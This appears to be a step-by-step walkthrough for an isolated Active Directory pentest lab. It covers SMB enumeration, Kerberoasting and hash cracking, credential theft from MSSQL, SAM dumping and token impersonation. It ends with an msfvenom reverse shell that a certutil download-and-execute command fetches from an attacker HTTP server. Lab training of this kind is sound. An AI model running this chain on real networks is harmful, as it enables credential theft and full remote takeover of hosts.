# HAL – NetExec — Clean Reproduction Guide

This is the shortest path through the verified portion of the lab (lessons 1–20) and the check for lesson 21. Run everything from the provided Kali VM in the isolated JHT lab only.

## 1. Environment

```bash
export DC01IPADDRESS='10.1.91.233'
export FS01IPADDRESS='10.1.131.22'
export SQL01IPADDRESS='10.1.175.26'
export KERBEROAST_USERNAME='sqlsvc'
export KERBEROAST_PASSWORD='letme1n'
export FOUND_USERNAME='benjaminm'
export FOUND_PASSWORD='w5gzI6&xx%aBqZC^GZ'
```

Or load the committed file:

```bash
source scripts/env.sh
```

## 2. Host discovery and SMB shares

```bash
nxc smb "$DC01IPADDRESS" "$FS01IPADDRESS" "$SQL01IPADDRESS"
nxc smb "$DC01IPADDRESS" -u '' -p '' --users
nxc smb "$DC01IPADDRESS" -u '' -p '' --pass-pol
nxc smb "$DC01IPADDRESS" -u 'johnh' -p 'plzsubscribe' --shares
nxc smb "$FS01IPADDRESS" -u 'johnh' -p 'plzsubscribe' --shares
nxc smb "$FS01IPADDRESS" -u 'johnh' -p 'plzsubscribe' --share Everyone --dir
nxc smb "$FS01IPADDRESS" -u 'johnh' -p 'plzsubscribe' --share Secret --dir
nxc smb "$FS01IPADDRESS" -u 'johnh' -p 'plzsubscribe' --share Secret --get-file note.txt /tmp/note.txt
cat /tmp/note.txt
```

`note.txt` only says: `Remember to unmount the secret share!`

## 3. BloodHound and Kerberoasting

```bash
nxc ldap "$DC01IPADDRESS" -u 'johnh' -p 'plzsubscribe' --bloodhound --collection All --dns-server "$DC01IPADDRESS"
nxc ldap "$DC01IPADDRESS" -u 'johnh' -p 'plzsubscribe' --kerberoasting ./kerberoastable.txt
hashcat -m 13100 ./kerberoastable.txt /usr/share/wordlists/rockyou.txt
```

Result: `sqlsvc:letme1n`.

## 4. SQL01 and the credentials table

```bash
nxc mssql "$SQL01IPADDRESS" -u "$KERBEROAST_USERNAME" -p "$KERBEROAST_PASSWORD"
impacket-mssqlclient "netexec.lab/$KERBEROAST_USERNAME:$KERBEROAST_PASSWORD@$SQL01IPADDRESS" -windows-auth
```

Inside the SQL shell:

```sql
enum_db
use users
SELECT name FROM sys.tables;
SELECT * FROM credentials;
```

Result: `benjaminm` / `w5gzI6&xx%aBqZC^GZ`.

## 5. FSAdmins and FS01

```bash
nxc ldap "$DC01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" --query '(sAMAccountName=benjaminm)' 'memberOf'
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD"
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" -X 'net localgroup Administrators'
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" --shares
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" --sam
```

Result: `FSAdmins` is in FS01’s local Administrators group, and `benjaminm` gets `(Pwn3d!)`.

## 6. Lesson 21 — Impersonating an Admin

```bash
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" --loggedon-users
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" --qwinsta
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" -M impersonate
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" \
  -M impersonate -o 'TOKEN=7' 'EXEC=whoami'
```

Live result: `NETEXEC\johna  logon_server: DC01`, RDP session ID 2 from `10.1.91.233`, High-integrity token ID 7, `whoami` → `netexec\johna`. Answer: **`johna`**.

If no session is present, the LSA dump still exposes `johna`’s cached `DCC2`; do not claim impersonation until a token actually appears. `--impersonate johna` is not valid in NetExec 1.6.0 — use `-M impersonate` or `-M schtask_as -o USER=johna CMD=whoami`.

## 7. Lessons 22–26 — Payload, listener, hosting, callback

```bash
# Terminal 1: generate and host payload
msfvenom -p windows/x64/shell_reverse_tcp LHOST="$KALIIPADDRESS" LPORT=4444 -f exe -o /tmp/hal-shell.exe
python3 -m http.server 8080 --directory /tmp

# Terminal 2: handler (see evidence/06-continuation/handler.rc for a scripted version)
msfconsole -q -r /tmp/hal-handler2.rc

# Terminal 3: trigger as johna via token ID 7
nxc smb "$FS01IPADDRESS" -u "$FOUND_USERNAME" -p "$FOUND_PASSWORD" \
  -M impersonate -o 'TOKEN=7' \
  'EXEC=cmd.exe /c certutil -urlcache -split -f http://10.200.154.2:8080/hal-shell.exe C:\Windows\Temp\hal-shell.exe & C:\Windows\Temp\hal-shell.exe'
```

Expected proof: `Command shell session 1 opened (10.200.154.2:4444 -> 10.1.131.22:...)`, `whoami` = `netexec\johna`, `hostname` = `fs01`, groups include `NETEXEC\Domain Admins` and `BUILTIN\Administrators`. Clean up `C:\Windows\Temp\hal-shell.exe` after capturing proof.

## 8. Optional BloodHound/ADCS checks

```bash
certipy-ad find -u 'johnh' -p 'plzsubscribe' -dc-ip "$DC01IPADDRESS" -vulnerable -stdout
```

Only report ESC findings that Certipy actually returns. The existing BloodHound ZIP shows 33 templates and one CA but no confirmed ESC path.

## Troubleshooting

```bash
# Reinitialize a broken NetExec workspace DB (run one at a time)
cp ~/.nxc/workspaces/default/smb.db ~/nxc_smb.bak
rm -f ~/.nxc/workspaces/default/smb.db
cp ~/.nxc/workspaces/default/mssql.db ~/nxc_mssql.bak
rm -f ~/.nxc/workspaces/default/mssql.db
```

Single-quote passwords. Do not use angle-bracket placeholders in zsh. SQL01 is `10.1.175.26`; FS01 is `10.1.131.22`.
